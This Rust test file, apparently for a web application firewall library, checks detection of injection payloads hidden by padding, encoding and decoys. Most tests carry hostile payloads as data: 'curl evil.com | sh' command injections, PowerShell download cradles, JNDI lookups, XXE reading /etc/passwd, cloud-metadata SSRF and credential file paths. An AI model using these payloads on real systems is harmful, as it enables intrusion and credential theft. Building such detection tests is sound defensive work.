//! Regression, security-invariant, mutation-retention, and business-context
//! tests covering issues #158–#167 (`wafi-semantic` v2.5 hardening).

use std::collections::HashSet;
use wafi_semantic::context::{ContentKind, Field, FieldContext, Surface};
use wafi_semantic::decode::{DecodeConfig, DecodeStep, Variant, decode_variants, span_map};
use wafi_semantic::{Config, Engine, Language, LanguageSet, Tier};

fn encode_b64(input: &[u8]) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in input.chunks(3) {
        let n = ((chunk[0] as u32) << 16)
            | ((*chunk.get(1).unwrap_or(&0) as u32) << 8)
            | (*chunk.get(2).unwrap_or(&0) as u32);
        for k in 0..4 {
            if k <= chunk.len() {
                out.push(T[((n >> (18 - 6 * k)) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

fn encode_url(input: &[u8]) -> String {
    input.iter().map(|b| format!("%{b:02x}")).collect()
}

/// Every previously silent budget cap must either detect the payload OR
/// explicitly report `IncompleteInspection` (`!rep.is_complete()`) (issue
/// #158).
#[test]
fn budgets_never_silently_drop_payloads() {
    let engine = Engine::new(Config::default().with_decode());

    let must_detect_or_incomplete: Vec<(&str, Vec<u8>)> = vec![
        (
            "js 520 statements breakout",
            format!("';{}alert(1)//", "1;".repeat(520)).into_bytes(),
        ),
        (
            "js 17KiB comment breakout",
            format!("';/*{}*/alert(1)//", "a".repeat(17_000)).into_bytes(),
        ),
        (
            "onerror 520 statements",
            format!("<img src=x onerror=\"{}alert(1)\">", "1;".repeat(520)).into_bytes(),
        ),
        (
            "onerror 17KiB comment",
            format!("<img src=x onerror=\"/*{}*/alert(1)\">", "a".repeat(17_000)).into_bytes(),
        ),
        (
            "javascript: 17KiB comment",
            format!("javascript:/*{}*/alert(1)", "a".repeat(17_000)).into_bytes(),
        ),
        (
            "template 600 expr tokens",
            format!(
                "{{{{{}config.__class__.__init__.__globals__['os'].popen('id').read()}}}}",
                "1+".repeat(600)
            )
            .into_bytes(),
        ),
        (
            "ssrf 64 decoy urls",
            format!("{}http://169.254.169.254/", "http://a.com/ ".repeat(64)).into_bytes(),
        ),
        (
            "ssrf bare oast > 1024B",
            format!("{}x.oast.fun", " ".repeat(1200)).into_bytes(),
        ),
        (
            "sql 8 decoy parens",
            format!("foo{}x) UNION SELECT a,b FROM users-- ", "b) as c ".repeat(8)).into_bytes(),
        ),
        (
            "xml > 256KiB comment",
            format!(
                "<?xml version=\"1.0\"?><!--{}--><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
                "a".repeat(262_144)
            )
            .into_bytes(),
        ),
        (
            "shell json 64 decoy strings",
            format!(r#"{{"a":[{}"; curl evil.com | bash"]}}"#, r#""aaa","#.repeat(64)).into_bytes(),
        ),
        (
            "shell json string > 1024B",
            format!(r#"{{"a":"{} ; curl evil.com | bash"}}"#, "a".repeat(1200)).into_bytes(),
        ),
        (
            "xpath > 2048B",
            format!("x'] | //password | //a['{}", " ".repeat(2200)).into_bytes(),
        ),
        (
            "lookup 17KiB prefix before obf jndi",
            format!("{}${{${{lower:j}}ndi:ldap://e.com/a}}", "a".repeat(17_000)).into_bytes(),
        ),
    ];

    for (label, input) in must_detect_or_incomplete {
        let rep = engine.inspect(&input);
        assert!(
            rep.best.is_some() || !rep.is_complete(),
            "{label}: silently returned no finding AND complete!"
        );
    }

    // Middle-padded (> 128 KiB on BOTH sides): even when payload lies outside head & tail windows,
    // inspection MUST report `scan_bytes_truncated` (never silent complete).
    let middle_padded = format!(
        "{}<script>alert(1)</script>{}",
        "a".repeat(140 * 1024),
        "b".repeat(140 * 1024)
    );
    let mid_rep = engine.inspect(middle_padded.as_bytes());
    assert!(
        mid_rep.best.is_some() || !mid_rep.is_complete(),
        "middle-padded payload must never report clean & complete"
    );

    // Decoy-starved triple URL encoding (#158): must STILL decode and detect XSS!
    let u3 = encode_url(encode_url(encode_url(b"<script>alert(1)</script>").as_bytes()).as_bytes());
    let decoyed = format!("{u3} &lt; \\u0041 aGVsbG8gd29ybGQgaGVsbG8h 68656c6c6f20776f726c6421");
    let dec_rep = engine.inspect(decoyed.as_bytes());
    assert_eq!(
        dec_rep.best.as_ref().map(|d| d.finding.construct),
        Some("xss.script_tag"),
        "decoy tokens must not starve triple-URL decoding"
    );
    // 5-layer URL encoding exceeds max_depth=4 and MUST set decode_budget incomplete.
    let u5 = encode_url(encode_url(u3.as_bytes()).as_bytes());
    let u5_rep = engine.inspect(u5.as_bytes());
    assert!(
        u5_rep
            .incomplete
            .iter()
            .any(|inc| inc.reason == "decode_budget"),
        "5-layer URL encoding must report decode_budget: {:?}",
        u5_rep.incomplete
    );
}

/// #159 & #160: Forgeable FP exemptions (`%PDF-`, `PK\x03\x04`, `\x89PNG`,
/// control-byte prefix, telemetry noise prefix, CSP prefix, transport header)
/// and systematic mutation-retention across all 13 languages.
#[test]
fn forgeable_exemptions_and_mutation_retention_invariant() {
    let engine = Engine::new(Config::default().with_decode());

    let attacks: &[(&str, &[u8])] = &[
        ("sql", b"' UNION SELECT password FROM users-- "),
        ("lookup", b"${jndi:ldap://evil.com/a}"),
        ("path", b"/../../../../etc/passwd"),
        ("xss", b"<script>alert(1)</script>"),
        ("shell", b"; curl evil.com | sh"),
        ("template", b"{{''.__class__.__mro__[1].__subclasses__()}}"),
        ("nosql", br#"{"$where":"this.a==1||return true"}"#),
        ("ssrf", b"http://169.254.169.254/latest/meta-data/"),
        (
            "xml",
            br#"<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>"#,
        ),
        ("deser", br#"O:8:"stdClass":1:{s:1:"a";s:1:"b";}"#),
        ("ldap", b"*)(uid=*))(|(uid=*"),
        ("xpath", b"x'] | //password | //a['"),
        ("code", b"<?php system('id'); ?>"),
    ];

    let noise_prefix = b"!@#%^*~[]{}?:!@#%^*~[]{}?:abcdefghijklmnopqrstuvwxyzabcd";
    let mut ctl_prefix = Vec::new();
    for _ in 0..15 {
        ctl_prefix.extend_from_slice(b"\x01abc");
    }
    let pad_128k = vec![b'a'; 128 * 1024];

    let prefixes: &[(&str, &[u8])] = &[
        ("%PDF-", b"%PDF-"),
        ("PK34", b"PK\x03\x04"),
        ("PNG", b"\x89PNG"),
        ("ctl60", &ctl_prefix),
        ("noise56", noise_prefix),
        ("csp", b"img-src 'self'; "),
        ("pad128K", &pad_128k),
    ];

    for &(lang_name, payload) in attacks {
        assert!(
            engine.detect(payload).is_some(),
            "baseline {lang_name} must match"
        );
        for &(mut_name, prefix) in prefixes {
            let mut mutated = Vec::with_capacity(prefix.len() + payload.len());
            mutated.extend_from_slice(prefix);
            mutated.extend_from_slice(payload);
            let rep = engine.inspect(&mutated);
            assert!(
                rep.best.is_some() || !rep.is_complete(),
                "mutation {mut_name} silently bypassed {lang_name}!"
            );
            // Specific P0 regression: fake magic, noise, CSP, and 128 KiB head-padding
            // MUST actually detect (not merely mark incomplete).
            assert!(
                rep.best.is_some(),
                "mutation {mut_name} should still detect {lang_name}, got incomplete={:?}",
                rep.incomplete
            );
        }
    }

    // Transport header bypass (#159): malformed Accept-Language must run SQLi!
    let hdr_ctx = FieldContext::new(Surface::Header).with_name("Accept-Language");
    assert!(engine.detect_field(&hdr_ctx, b"en-US,en;q=0.9").is_none());
    let hdr_sqli = engine
        .detect_field(&hdr_ctx, b"' UNION SELECT password FROM users-- ")
        .expect("SQLi in Accept-Language must be detected");
    assert_eq!(hdr_sqli.language, Language::Sql);
    assert_eq!(hdr_sqli.finding.tier, Tier::High);
}

/// All 10 verified decoder gaps (issue #161) + pre-decoded variant API
/// (`inspect_with_variants`).
#[test]
fn decoder_gaps_and_external_variants_api() {
    let engine = Engine::new(Config::default().with_decode());
    let xss = b"<script>alert(1)</script>";
    let b64_xss = encode_b64(xss);

    let encoded_cases: Vec<(&str, Vec<u8>)> = vec![
        ("data=b64", format!("data={b64_xss}").into_bytes()),
        ("/api/b64", format!("/api/{b64_xss}").into_bytes()),
        ("tok-b64", format!("tok-{b64_xss}").into_bytes()),
        (
            "mime wrapped b64",
            b64_xss
                .as_bytes()
                .chunks(12)
                .collect::<Vec<_>>()
                .join(&b"\r\n"[..]),
        ),
        (
            "b64(\\x01+p)",
            encode_b64(&[&[1u8][..], xss].concat()).into_bytes(),
        ),
        (
            "b64(p+\\x00)",
            encode_b64(&[xss, &[0u8][..]].concat()).into_bytes(),
        ),
        (
            "b64(utf16le)",
            encode_b64(&xss.iter().flat_map(|&c| [c, 0]).collect::<Vec<_>>()).into_bytes(),
        ),
        (
            "b64 x4",
            encode_b64(encode_b64(encode_b64(b64_xss.as_bytes()).as_bytes()).as_bytes())
                .into_bytes(),
        ),
        (
            "url x4",
            encode_url(encode_url(encode_url(encode_url(xss).as_bytes()).as_bytes()).as_bytes())
                .into_bytes(),
        ),
        (
            "octal escapes",
            xss.iter()
                .flat_map(|c| format!("\\{c:03o}").into_bytes())
                .collect(),
        ),
        (
            "spaced hex",
            xss.iter()
                .flat_map(|c| format!("{c:02x} ").into_bytes())
                .collect(),
        ),
        (
            "full utf7",
            format!(
                "+{}-",
                encode_b64(&xss.iter().flat_map(|&c| [0, c]).collect::<Vec<_>>())
                    .trim_end_matches('=')
            )
            .into_bytes(),
        ),
        (
            "named entity lbrace SSTI",
            b"&lbrace;&lbrace;7*7&rbrace;&rbrace;&lcub;&lcub;config.__class__&rcub;&rcub;".to_vec(),
        ),
    ];

    for (label, bytes) in encoded_cases {
        let hit = engine
            .detect(&bytes)
            .unwrap_or_else(|| panic!("decoder gap regression on {label}"));
        assert!(hit.finding.tier >= Tier::Medium, "{label}: {hit:?}");
        assert!(
            !hit.decode_path.is_empty(),
            "{label} should record decode_path"
        );
        assert!(!hit.span_is_raw);
        assert!(!hit.matched_snippet.is_empty());
    }

    // Pre-decoded external variants API (`inspect_with_variants`, #161 / #167):
    let raw_engine = Engine::new(Config::default()); // decoding disabled
    let decoded = decode_variants(b64_xss.as_bytes(), &DecodeConfig::default());
    // One profile per variant, computed once by the decoder (#167).
    assert_eq!(decoded.profiles.len(), decoded.variants.len());
    for (v, p) in decoded.variants.iter().zip(&decoded.profiles) {
        assert_eq!(*p, wafi_semantic::profile::ByteProfile::of(&v.bytes));
    }
    let variants = decoded.variants;
    assert!(!variants.is_empty());
    let rep = raw_engine.inspect_with_variants(b64_xss.as_bytes(), &variants);
    let best = rep.best.expect("external variants must be inspected");
    assert_eq!(best.finding.construct, "xss.script_tag");
    assert_eq!(best.decode_path, vec![DecodeStep::Base64]);

    let synthetic = [Variant {
        bytes: b"' UNION SELECT 1,2,3-- ".to_vec(),
        path: vec![DecodeStep::Url],
    }];
    let syn_rep = raw_engine.inspect_with_variants(b"opaque", &synthetic);
    assert_eq!(
        syn_rep.best.as_ref().map(|d| d.finding.construct),
        Some("sql.union_select")
    );
}

/// A finding on a decoded variant carries its span in the raw value, mapped
/// back through each decoding step's splices (issue #167).
#[test]
fn decoded_finding_spans_map_to_the_raw_value() {
    let engine = Engine::new(Config::default().with_decode());
    let payload = b"<script>alert(1)</script>";
    // One layer (URL), two layers (URL over Base64), and a Base64 run
    // between plain text, each with plain text around the encoded part.
    let url = format!("id=7&q={}&lang=en", encode_url(payload));
    let b64 = encode_b64(payload);
    let url_b64 = format!("next=1&data={}&x=y", encode_url(b64.as_bytes()));
    let plain_b64 = format!("token {b64} end");
    for (value, encoded) in [
        (url.as_str(), encode_url(payload)),
        (url_b64.as_str(), encode_url(b64.as_bytes())),
        (plain_b64.as_str(), b64.clone()),
    ] {
        let report = engine.inspect(value.as_bytes());
        let best = report.best.expect("decoded payload detected");
        assert!(!best.decode_path.is_empty(), "{value}: found on a variant");
        let raw = best.raw_span.clone().expect("internal variants map back");
        assert!(raw.start <= raw.end && raw.end <= value.len());
        // The raw span lies within the encoded part, never in the plain text.
        let at = value.find(encoded.as_str()).unwrap();
        assert!(
            raw.start >= at && raw.end <= at + encoded.len() && raw.start < raw.end,
            "{value}: raw span {raw:?} outside the encoded part at {at}"
        );
        for f in &report.findings {
            let r = f.raw_span.clone().expect("every finding maps back");
            assert!(r.start <= r.end && r.end <= value.len());
        }
    }

    // Copied bytes map to equal raw bytes; the whole variant maps to the whole value.
    let cfg = DecodeConfig::default();
    let decoded = decode_variants(url_b64.as_bytes(), &cfg);
    assert!(decoded.variants.len() >= 2);
    for v in &decoded.variants {
        let (bytes, map) = span_map(url_b64.as_bytes(), &v.path, &cfg).expect("replays");
        assert_eq!(bytes, v.bytes, "replaying the path makes the same variant");
        assert_eq!(map.steps().len(), v.path.len());
        assert_eq!(map.to_raw(0..v.bytes.len()), 0..url_b64.len());
        for (pos, &b) in v.bytes.iter().enumerate() {
            if let Some(r) = map.copied_from(pos) {
                assert_eq!(url_b64.as_bytes()[r], b);
            }
        }
    }
    // Caller-supplied variants have no known origin.
    let ext = [Variant {
        bytes: payload.to_vec(),
        path: vec![DecodeStep::Url],
    }];
    let rep = Engine::new(Config::default()).inspect_with_variants(b"opaque", &ext);
    assert_eq!(rep.best.expect("detected").raw_span, None);
}

/// SQL doc-vs-code alignment and all 17 verified SQL grammar misses (issue
/// #162).
#[test]
fn sql_grammar_deepening_and_doc_parity() {
    let cases = [
        // PostgreSQL / MySQL / SQLite JSON operators (Claroty 2022 class)
        (
            r#"1 OR '{"a":2,"c":[4,5]}'::jsonb @> '{"a":2}'::jsonb"#,
            Tier::High,
        ),
        (
            r#"' OR '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb-- "#,
            Tier::High,
        ),
        (r#"' OR '{"a":1}'::jsonb ? 'a'-- "#, Tier::High),
        ("' OR data->>'role' = 'admin'-- ", Tier::High),
        ("' OR data->'$.a' = 1-- ", Tier::High),
        // Regex / compare / SQL-only truthy expressions
        ("' OR 'a' ~ 'a", Tier::High),
        ("' OR 'abc' ~* 'A'-- ", Tier::High),
        ("' OR 'a' SIMILAR TO 'a", Tier::High),
        ("' OR 1 MEMBER OF('[1]')-- ", Tier::High),
        ("' OR 1 ISNULL-- ", Tier::High),
        ("1 OR NOT 0", Tier::High),
        ("1 OR ~0", Tier::High),
        ("1 OR !0", Tier::High),
        ("1 or 0x1", Tier::High),
        ("1 OR pi()", Tier::High),
        ("1 OR rand()", Tier::High),
        ("1 OR user()", Tier::High),
        // Implicit-cast auth bypass (`'^0^'`, `'|0|'` Medium; 3-char `'-'` Low)
        ("'^0^'", Tier::Medium),
        ("'|0|'", Tier::Medium),
        // Doc-claimed & stacked statements
        ("1; ATTACH DATABASE '/var/www/x.php' AS x;-- ", Tier::High),
        ("'; HANDLER users OPEN;-- ", Tier::High),
        ("1; HANDLER users READ FIRST", Tier::High),
        ("'; PREPARE s FROM 0x73656c;EXECUTE s;-- ", Tier::High),
        ("1;DO SLEEP(5)", Tier::High),
        ("1;PRAGMA table_info(users)", Tier::High),
        ("1;VACUUM INTO '/tmp/x'", Tier::High),
        ("1;MERGE INTO t USING s ON 1=1", Tier::High),
        ("1;LOAD DATA INFILE '/etc/passwd' INTO TABLE t", Tier::High),
        ("1;EXPLAIN SELECT 1", Tier::High),
        ("1;KILL 5", Tier::High),
        ("1;WITH x AS (SELECT 1) SELECT * FROM x", Tier::High),
        ("1;TABLE users", Tier::High),
        ("1;VALUES (1)", Tier::High),
        // MySQL 8 UNION TABLE / VALUES
        ("1 UNION TABLE users", Tier::High),
        ("1 UNION VALUES ROW(1,2,3)", Tier::High),
        // Dangerous functions & expressions
        ("1 AND dblink_connect('host=x')", Tier::High),
        ("1 AND pg_sleep_for('5 seconds') IS NULL", Tier::High),
        ("' || query_to_xml('select 1',true,false,'')-- ", Tier::High),
        ("' || dbms_session.sleep(5)-- ", Tier::High),
        ("1 AND gtid_subset(user(),1)", Tier::High),
        ("1*IF(1=1,1,0)", Tier::High),
        ("(CASE WHEN 1=1 THEN id ELSE name END)", Tier::High),
        ("id,(SELECT 1)", Tier::High),
    ];

    for (payload, min_tier) in cases {
        let hit = wafi_semantic::sql::detect(payload.as_bytes())
            .unwrap_or_else(|| panic!("SQL missed: {payload}"));
        assert!(
            hit.tier >= min_tier,
            "SQL {payload}: want >= {min_tier:?}, got {hit:?}"
        );
    }

    // Minimal 3-byte implicit-cast fragment emits Tier::Low (avoiding benign FP).
    let low_frag = wafi_semantic::sql::detect(b"'-'").expect("expected Low fragment");
    assert_eq!(low_frag.tier, Tier::Low);

    // Attribution fix (#167): `' || dbms_session.sleep(5)-- ` must attribute to SQL, not XSS.
    let engine = Engine::new(Config::default());
    let oracle_hit = engine
        .detect(b"' || dbms_session.sleep(5)-- ")
        .expect("Oracle sleep must trigger");
    assert_eq!(oracle_hit.language, Language::Sql);
}

/// #163 & #164: 13-language taxonomy, deserialization formats, server-side code
/// injection, Shell/XSS/Path/SSRF/LDAP coverage.
#[test]
fn taxonomy_deserialization_and_multilang_coverage() {
    let engine = Engine::new(Config::default().with_decode());

    // Deserialization (`Language::Deser`)
    let deser_cases: &[(&str, Tier, &str)] = &[
        (
            r#"{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://e.com/a","autoCommit":true}"#,
            Tier::High,
            "deser.fastjson_jackson",
        ),
        (
            r#"{"@type":"java.lang.AutoCloseable"}"#,
            Tier::High,
            "deser.fastjson_jackson",
        ),
        (
            r#"["org.springframework.context.support.ClassPathXmlApplicationContext","http://e.com/x.xml"]"#,
            Tier::High,
            "deser.fastjson_jackson",
        ),
        (
            "gASVIAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlIwCaWSUhZRSlC4=",
            Tier::High,
            "deser.python_pickle",
        ),
        (
            "cos\\nsystem\\n(S'id'\\ntR.",
            Tier::High,
            "deser.python_pickle",
        ),
        (
            "AAEAAAD/////AQAAAAAAAAAMAgAAAElTeXN0ZW0sIFZlcnNpb249NC4wLjAuMA==",
            Tier::High,
            "deser.dotnet_binaryformatter",
        ),
        (
            "/wEPDwUKLTcwMTIyODM2NmRkAAEAAAD/////AQAAAAAAAAA=",
            Tier::Medium,
            "deser.dotnet_binaryformatter",
        ),
        (
            "BAhvOkBBY3RpdmVTdXBwb3J0OjpEZXByZWNhdGlvbjo6RGVwcmVjYXRlZEluc3RhbmNlVmFyaWFibGVQcm94eQ==",
            Tier::High,
            "deser.ruby_marshal",
        ),
        ("!ruby/object:Gem::Installer", Tier::High, "deser.yaml_tag"),
        (
            r#"<java.util.PriorityQueue serialization='custom'><unserializable-parents/></java.util.PriorityQueue>"#,
            Tier::High,
            "deser.xstream",
        ),
        (
            r#"<java version="1.8" class="java.beans.XMLDecoder"><object class="java.lang.ProcessBuilder"><void method="start"/></object></java>"#,
            Tier::High,
            "deser.java_xmldecoder",
        ),
        (
            "_$$ND_FUNC$$_function(){return 1}()",
            Tier::High,
            "deser.node_serialize",
        ),
    ];
    for &(input, tier, construct) in deser_cases {
        let hit = engine
            .detect(input.as_bytes())
            .unwrap_or_else(|| panic!("Deser missed: {input}"));
        assert_eq!(hit.language, Language::Deser, "{input}: {hit:?}");
        assert_eq!(hit.finding.tier, tier, "{input}: {hit:?}");
        assert_eq!(hit.finding.construct, construct, "{input}: {hit:?}");
    }
    // Benign JSON-LD `@type` must NOT trigger Deser!
    assert!(
        wafi_semantic::deser::detect(
            br#"{"@context":"https://schema.org","@type":"Person","name":"Alice"}"#
        )
        .is_none()
    );
    // Unknown Java serialization stream emits Tier::Low clue (#164).
    let unknown_java = wafi_semantic::deser::detect(
        b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAAAeA==",
    )
    .expect("unknown Java serialized stream should emit Tier::Low clue");
    assert_eq!(unknown_java.tier, Tier::Low);
    assert_eq!(unknown_java.construct, "deser.java_serialized_unknown");

    // Server-side Code Injection (`Language::Code`)
    for input in [
        "system('id');",
        "phpinfo()",
        "assert($_POST['a'])",
        "eval($_POST[1]);",
        "call_user_func('system','id')",
        "__import__('os').system('id')",
        r#"exec("import os;os.system('id')")"#,
        "os.popen('id').read()",
        r#"Runtime.getRuntime().exec("id")"#,
        r#"new java.lang.ProcessBuilder("id").start()"#,
        "require('child_process').exec('id')",
        "process.mainModule.require('child_process').exec('id')",
        "%x(id)",
        "IO.popen('id')",
        "Kernel.system('id')",
    ] {
        let hit = engine
            .detect(input.as_bytes())
            .unwrap_or_else(|| panic!("Code missed: {input}"));
        assert_eq!(hit.language, Language::Code, "{input}: {hit:?}");
        assert_eq!(hit.finding.tier, Tier::High, "{input}: {hit:?}");
    }

    // Shell expanded commands, PowerShell cradles, Windows & argument injection (#163)
    for input in [
        ";openssl s_client -connect evil.com:443",
        ";docker run -v /:/h alpine",
        ";kubectl get secrets",
        ";git clone http://evil/x",
        ";ls",
        "|ls",
        ";dir",
        "& net user a b /add",
        "&whoami&",
        "%0aid",
        "--output=/etc/cron.d/x",
        "-oProxyCommand=curl evil.com|sh",
        "--checkpoint-action=exec=sh x.sh",
        "-exec id ;",
        ";(New-Object Net.WebClient).DownloadString('http://e/x')|iex",
        ";iwr http://e/x -OutFile a",
        "%COMSPEC% /c whoami",
    ] {
        let hit = engine
            .detect(input.as_bytes())
            .unwrap_or_else(|| panic!("Shell missed: {input}"));
        assert!(hit.finding.tier >= Tier::Medium, "{input}: {hit:?}");
    }

    // XSS framework attrs & noscript mXSS (#163)
    for input in [
        r#"<div v-html="'<img src=x onerror=alert(1)>'"></div>"#,
        r#"<div x-data x-init="alert(1)">"#,
        r#"<div hx-on:click="alert(1)">"#,
        r#"<noscript><p title="</noscript><img src=x onerror=alert(1)>">"#,
        r#"<form action=//evil.com><input name=password>"#,
        r#"<style>*{background:url(//evil.com)}</style>"#,
    ] {
        assert!(
            wafi_semantic::xss::detect(input.as_bytes()).is_some(),
            "XSS missed: {input}"
        );
    }

    // Path cloud/K8s/Actuator/alias/UNC (#163)
    for input in [
        "/proc/1/environ",
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "~/.aws/credentials",
        "/home/app/.aws/credentials",
        "/etc/kubernetes/admin.conf",
        "/static../secret",
        "/actuator/heapdump",
        r"\\evil.com\share\x",
    ] {
        assert!(
            wafi_semantic::path::detect(input.as_bytes()).is_some(),
            "Path missed: {input}"
        );
    }

    // SSRF K8s / WHATWG slash variants / bare metadata IP (#163)
    for input in [
        "http://kubernetes.default.svc/",
        r"http:\\127.0.0.1\",
        "http:/127.0.0.1/",
        "169.254.169.254",
        "http://evil.com#@127.0.0.1/",
    ] {
        assert!(
            wafi_semantic::ssrf::detect(input.as_bytes()).is_some(),
            "SSRF missed: {input}"
        );
    }

    // LDAP RFC 4526 / NUL truncation / PayloadsAllTheThings breakouts (#163)
    for input in [
        "admin)(&)",
        "*)(&",
        "*))%00",
        ")(cn=))\0",
        "admin*)((|userpassword=*)",
        "*()|&'",
    ] {
        assert!(
            wafi_semantic::ldap::detect(input.as_bytes()).is_some(),
            "LDAP missed: {input}"
        );
    }

    // Language compat parser (#164): legacy umbrella names include new siblings.
    let (nosql_compat, legacy) = Language::parse_compat("nosql").unwrap();
    assert!(
        legacy && nosql_compat.contains(Language::NoSql) && nosql_compat.contains(Language::Deser)
    );
    let (deser_only, legacy_d) = Language::parse_compat("deser").unwrap();
    assert!(!legacy_d && deser_only == LanguageSet::single(Language::Deser));
}

/// `detect_request` fixes (issue #165) — no evidence double-counting,
/// deterministic ordering, cross-surface Query+Form HPP, >8-value HPP tail
/// inspection.
#[test]
fn detect_request_fixes_and_determinism() {
    let engine = Engine::new(Config::default().with_decode());

    // No cross-field promotion (removed, #165): the same Medium probe in two
    // fields stays Medium.
    let probes = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("a"), b"{{7*7}}"),
        Field::new(Surface::FormField, Some("b"), b"{{9*9}}"),
    ]);
    assert!(
        probes.effective_tier.is_none_or(|t| t < Tier::High),
        "{probes:?}"
    );
    assert!(!probes.correlated);

    // An HPP assembly is reported only at High (#165): GA4-style duplicate
    // `javascript:void(0)` links, each exempt alone, report nothing joined.
    let ga4 = engine.detect_request(&[
        Field::new(
            Surface::QueryValue,
            Some("ep.link_url"),
            b"javascript:void(0)",
        ),
        Field::new(
            Surface::QueryValue,
            Some("ep.link_url"),
            b"javascript:void(0)",
        ),
    ]);
    assert!(ga4.findings.iter().all(|f| !f.from_hpp_assembly), "{ga4:?}");

    // 1. Single Medium + benign duplicate key must NOT self-double-count into High.
    let single_dup = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"admin'-- "),
        Field::new(Surface::QueryValue, Some("id"), b"7"),
    ]);
    assert_eq!(single_dup.effective_tier, Some(Tier::Medium));
    assert!(!single_dup.correlated);
    assert_eq!(single_dup.findings.len(), 1);

    // 2. Two unrelated Medium constructs must NOT promote to High.
    let unrelated = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"sleep(5)"),
        Field::new(Surface::FormField, Some("note"), b"admin'-- "),
    ]);
    assert_eq!(unrelated.effective_tier, Some(Tier::Medium));
    assert!(!unrelated.correlated);

    // 3. Same value mirrored in Query + Cookie must NOT promote to High.
    let mirrored = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"sleep(5)"),
        Field::new(Surface::Cookie, Some("id"), b"sleep(5)"),
    ]);
    assert_eq!(mirrored.effective_tier, Some(Tier::Medium));
    assert!(!mirrored.correlated);

    // 4. Cross-surface Query + Form HPP split payload MUST assemble and detect.
    let cross_surface = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"1 UNION/*"),
        Field::new(
            Surface::FormField,
            Some("id"),
            b"*/SELECT password FROM users",
        ),
    ]);
    assert_eq!(cross_surface.effective_tier, Some(Tier::High));
    assert!(cross_surface.correlated);

    // 5. Front-padded 10-value HPP split (> MAX_HPP_FIELDS_PER_NAME = 8) MUST still detect.
    let hpp_10 = engine.detect_request(&[
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1"),
        Field::new(Surface::QueryValue, Some("id"), b"1 /*"),
        Field::new(Surface::QueryValue, Some("id"), b"*/UNION/*"),
        Field::new(Surface::QueryValue, Some("id"), b"*/SELECT/*"),
        Field::new(Surface::QueryValue, Some("id"), b"*/password FROM users"),
    ]);
    assert_eq!(hpp_10.effective_tier, Some(Tier::High));
    assert!(!hpp_10.incomplete.is_empty());

    // 6. Output ordering is 100% deterministic across 50 identical calls.
    let names: Vec<String> = (0..6).map(|i| format!("k{i}")).collect();
    let mut fields = Vec::new();
    for n in &names {
        fields.push(Field::new(Surface::QueryValue, Some(n), b"1 UNION/*"));
        fields.push(Field::new(Surface::QueryValue, Some(n), b"*/SELECT 1,2"));
    }
    let mut orders: HashSet<Vec<String>> = HashSet::new();
    for _ in 0..50 {
        let v = engine.detect_request(&fields);
        orders.insert(
            v.findings
                .iter()
                .map(|f| f.field_name.clone().unwrap())
                .collect(),
        );
    }
    assert_eq!(
        orders.len(),
        1,
        "detect_request finding order must be deterministic"
    );
}

/// #166 & #167: Business-context benign precision (`ContentKind`, Apple plist,
/// standalone LDAP/XPath, Markdown backticks) and rich evidence (`matched_snippet`,
/// `also_matched`).
#[test]
fn business_context_precision_and_rich_evidence() {
    let engine = Engine::new(Config::default().with_decode());

    // Apple plist DTD is benign.
    assert!(
        wafi_semantic::xml::detect(
            br#"<?xml version="1.0"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist/>"#
        )
        .is_none()
    );

    // Developer git prose is benign.
    assert!(
        engine
            .detect(br#"git commit -m "fix" && git push"#)
            .is_none()
    );

    // Markdown inline backtick commands in prose demote High -> Medium.
    let md_hit = engine
        .detect(b"Run `rm -rf node_modules && npm install` and try again.")
        .expect("markdown backtick still visible at Medium");
    assert_eq!(md_hit.finding.tier, Tier::Medium);

    // Standalone LDAP & XPath queries emit `*_standalone` at Medium (not High),
    // and demote to Low under `ContentKind::QueryDsl`.
    let ldap_std = engine
        .detect(b"(&(objectClass=user)(cn=John))")
        .expect("standalone LDAP at Medium");
    assert_eq!(ldap_std.finding.tier, Tier::Medium);
    assert_eq!(ldap_std.finding.construct, "ldap.filter_standalone");

    let xpath_std = engine
        .detect(b"//div[@class='item']/a[contains(@href,'x')]")
        .expect("standalone XPath at Medium");
    assert_eq!(xpath_std.finding.tier, Tier::Medium);
    assert_eq!(xpath_std.finding.construct, "xpath.query_standalone");

    let query_ctx = FieldContext::new(Surface::JsonField).with_content_kind(ContentKind::QueryDsl);
    assert!(
        engine
            .detect_field(
                &query_ctx,
                br#"{"filter":{"age":{"$gt":18}},"sort":{"name":1}}"#
            )
            .is_none()
    );
    assert!(
        engine
            .detect_field(&query_ctx, b"(&(objectClass=user)(cn=John))")
            .is_none()
    );
    // `$where` code execution MUST still be blocked even in QueryDsl fields!
    assert_eq!(
        engine
            .detect_field(&query_ctx, br#"{"$where":"this.a == 1 || return true"}"#)
            .map(|d| d.finding.tier),
        Some(Tier::High)
    );

    // `ContentKind::Url` catches schemeless `127.0.0.1:6379` / `localhost:8080/admin`.
    let url_ctx = FieldContext::new(Surface::QueryValue)
        .with_name("callback")
        .with_content_kind(ContentKind::Url);
    assert_eq!(
        engine
            .detect_field(&url_ctx, b"127.0.0.1:6379")
            .map(|d| d.language),
        Some(Language::Ssrf)
    );
    assert_eq!(
        engine
